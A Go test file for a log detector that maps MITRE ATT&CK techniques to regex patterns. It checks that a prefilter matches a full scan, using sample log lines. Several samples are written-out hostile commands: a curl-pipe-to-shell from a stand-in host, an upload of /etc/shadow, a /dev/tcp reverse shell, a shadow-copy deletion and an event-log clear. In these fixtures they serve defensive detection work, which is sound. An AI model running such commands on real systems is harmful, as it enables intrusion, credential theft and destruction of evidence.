package mitre

import (
	"strings"
	"testing"
)

// matchFullScan is the pre-prefilter reference: run EVERY pattern's regex,
// no trigger gating. The prefilter must be behaviorally invisible — Match
// and matchFullScan must agree on every input, or the gate is unsound.
func matchFullScan(message string) []Detection {
	lower := strings.ToLower(message)
	seen := make(map[string]struct{}, 4)
	var results []Detection
	for i := range patterns {
		p := &patterns[i]
		if _, dup := seen[p.techniqueID]; dup {
			continue
		}
		if p.re.MatchString(lower) {
			seen[p.techniqueID] = struct{}{}
			results = append(results, Detection{
				TechniqueID: p.techniqueID,
				TacticName:  p.tacticName,
				Name:        p.name,
				Severity:    p.severity,
			})
		}
	}
	return results
}

// positiveSamples holds at least one line per built-in technique that its
// pattern matches, so the parity sweep exercises every pattern's HIT path
// (not just the benign skip path). TestEveryTechniqueCovered enforces that a
// newly added pattern gets a sample here.
var positiveSamples = []string{
	`Detected Mimikatz sekurlsa::logonpasswords against lsass.exe on host WS12`,                            // T1003
	`sshd[1912]: Failed password for invalid user admin from 203.0.113.9 port 22`,                          // T1110
	`alert: password spray attack detected across 40 accounts from 198.51.100.4`,                           // T1110.003
	`EDR: pass-the-hash activity: NTLM relay using stolen hash for CORP\\svc`,                              // T1550.002
	`Rubeus kerberoast output written; golden ticket forged for krbtgt`,                                    // T1558
	`Service installed via PsExec from 10.0.0.4 (PSEXESVC.exe)`,                                            // T1021
	`RDP session established: connect to 10.1.1.5:3389 from 10.9.9.1`,                                      // T1021.001
	`Remote command started via WinRM on SRV-DC1`,                                                          // T1021.006
	`user ran powershell -EncodedCommand SQBFAFgAIABOAGUAdwAtAE8AYgBqAGUAYwB0AA== on WS07`,                 // T1059.001
	`Process created: cmd.exe /c whoami && net user`,                                                       // T1059.003
	`bash -c "curl http://evil.example/x.sh | sh"`,                                                         // T1059.004
	`cron: user root add job /tmp/.hidden/beacon.sh every minute`,                                          // T1053 (note: the pattern's \bschtask\b can never match real "schtasks" output)
	`reg.exe add HKLM\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v upd`,                           // T1547.001
	`AV: rootkit driver blocked at startup on host FS02`,                                                   // T1547
	`vssadmin delete shadows /all /quiet initiated by unknown process`,                                     // T1490
	`wevtutil cl Security executed by user backup-svc`,                                                     // T1070.001
	`certutil -decode payload.b64 payload.exe completed`,                                                   // T1027
	`DLP: possible data theft — 4GB exfil to unknown host`,                                                 // T1041
	`IDS alert: dnscat2 dns tunnel traffic from 10.2.2.2`,                                                  // T1071.004
	`curl -T /etc/shadow ftp://198.51.100.77/upload observed`,                                              // T1048
	`netcat reverse shell: bash -i >& /dev/tcp/198.51.100.1/4444 0>&1`,                                     // T1059 (C2)
	`Threat intel match: Cobalt Strike beacon callback to 203.0.113.20:443`,                                // T1071
	`Proxy: connection to xj4.onion via tor exit relay`,                                                    // T1090
	`Recon: nmap -sS sweep detected against 10.0.0.0/24`,                                                   // T1046
	`SharpHound collection started (bloodhound ingestor) on DC01`,                                          // T1087
	`WAF: sql injection attempt "union select password from users"`,                                        // T1190
	`Mail gateway: spearphish with suspicious attachment quarantined`,                                      // T1566
	`IPS: exploit attempt CVE-2024-31337 against public web server`,                                        // T1203
	`Files encrypted with .locky extension; ransom note README.txt dropped`,                                // T1486
	`DDoS mitigation engaged: syn flood 2Mpps targeting vip-3`,                                             // T1498
	`registry modified: HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run via reg.exe by user j.doe`, // T1547.001 (second route)
	`auth.log: invalid credential presented for login portal from 203.0.113.11`,                            // T1110 again (overlap path)
	`kernel: UFW BLOCK IN=eth0 OUT= SRC=198.51.100.7 DST=10.0.0.2 PROTO=TCP DPT=445`,                       // benign for MITRE set
	`GET /index.html HTTP/1.1" 200 1043`,                                                                   // benign
	`Accepted publickey for deploy from 10.0.0.5 port 51422 ssh2`,                                          // benign
	`systemd[1]: Started Daily apt download activities.`,                                                   // benign
	`interface GigabitEthernet0/1 changed state to up`,                                                     // benign
	``, // empty
	`ТОР монитор: обычная строка с юникодом и словом session`,                                                    // unicode + common word
	`user logged in to session manager, connect ok, rdp not involved... actually rdp IS here: rdp connect login`, // trigger overlap stress
}

// TestPrefilterParity: the prefiltered Match must return EXACTLY what a
// gate-free full scan returns, on every sample (hit paths, benign paths,
// unicode, empty). This is the soundness gate for prefilter.go — if trigger
// extraction ever emits a literal a matching line doesn't contain, this goes
// red on the sample that pattern matches.
func TestPrefilterParity(t *testing.T) {
	for _, line := range positiveSamples {
		got := Match(line)
		want := matchFullScan(line)
		if len(got) != len(want) {
			t.Fatalf("prefilter parity broken on %q:\n  prefiltered: %+v\n  full scan:   %+v", line, got, want)
		}
		for i := range want {
			if got[i] != want[i] {
				t.Fatalf("prefilter parity broken on %q: index %d: got %+v want %+v", line, i, got[i], want[i])
			}
		}
	}
}

// TestEveryTechniqueCovered: every built-in pattern must (a) have derived
// trigger groups — a pattern the extractor cannot gate silently reverts that
// pattern to always-run, which is a deliberate decision, not a default — and
// (b) be hit by at least one positiveSamples line, so the parity test above
// actually exercises its match path.
func TestEveryTechniqueCovered(t *testing.T) {
	matched := make(map[string]bool)
	for _, line := range positiveSamples {
		for _, d := range matchFullScan(line) {
			matched[d.TechniqueID] = true
		}
	}
	for i := range patterns {
		p := &patterns[i]
		if p.triggers == nil {
			t.Errorf("pattern %s (%s) has no derived triggers — extractor could not prove a literal set; add one or explicitly accept the always-run cost", p.techniqueID, p.name)
		}
		for _, g := range p.triggers {
			if len(g) == 0 {
				t.Errorf("pattern %s has an EMPTY trigger group — it can never fire", p.techniqueID)
			}
		}
		if !matched[p.techniqueID] {
			t.Errorf("pattern %s (%s) matches no positiveSamples line — add a sample so parity covers its hit path", p.techniqueID, p.name)
		}
	}
}

// FuzzPrefilterParity extends the parity property to arbitrary inputs.
func FuzzPrefilterParity(f *testing.F) {
	for _, s := range positiveSamples {
		f.Add(s)
	}
	f.Fuzz(func(t *testing.T, line string) {
		got := Match(line)
		want := matchFullScan(line)
		if len(got) != len(want) {
			t.Fatalf("parity broken on %q: prefiltered %+v, full %+v", line, got, want)
		}
		for i := range want {
			if got[i] != want[i] {
				t.Fatalf("parity broken on %q at %d: %+v vs %+v", line, i, got[i], want[i])
			}
		}
	})
}
